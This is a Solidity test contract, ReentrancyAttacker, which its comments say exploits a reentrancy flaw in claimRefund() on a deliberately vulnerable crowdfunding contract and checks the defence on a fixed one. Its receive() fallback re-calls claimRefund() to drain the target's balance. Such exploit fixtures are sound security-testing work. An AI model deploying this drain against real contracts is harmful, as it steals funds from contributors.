// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IRefundTarget {
    function contribute(uint256 id) external payable;
    function claimRefund(uint256 id) external;
}

/// @title ReentrancyAttacker
/// @notice Exploits claimRefund() reentrancy on VulnerableCrowdfunding and tests defense on CrowdfundingPlatform.
contract ReentrancyAttacker {
    IRefundTarget public immutable TARGET;
    uint256 public targetCampaignId;
    uint256 public attackDeposit;
    bool private _attacking;

    constructor(address target) {
        TARGET = IRefundTarget(target);
    }

    /// @notice Deposits ETH into the target campaign.
    function deposit(uint256 campaignId) external payable {
        targetCampaignId = campaignId;
        attackDeposit = msg.value;
        TARGET.contribute{value: msg.value}(campaignId);
    }

    /// @notice Triggers the reentrancy exploit via claimRefund.
    function attack() external {
        _attacking = true;
        TARGET.claimRefund(targetCampaignId);
        _attacking = false;
    }

    receive() external payable {
        if (_attacking && address(TARGET).balance >= attackDeposit) {
            TARGET.claimRefund(targetCampaignId);
        }
    }
}
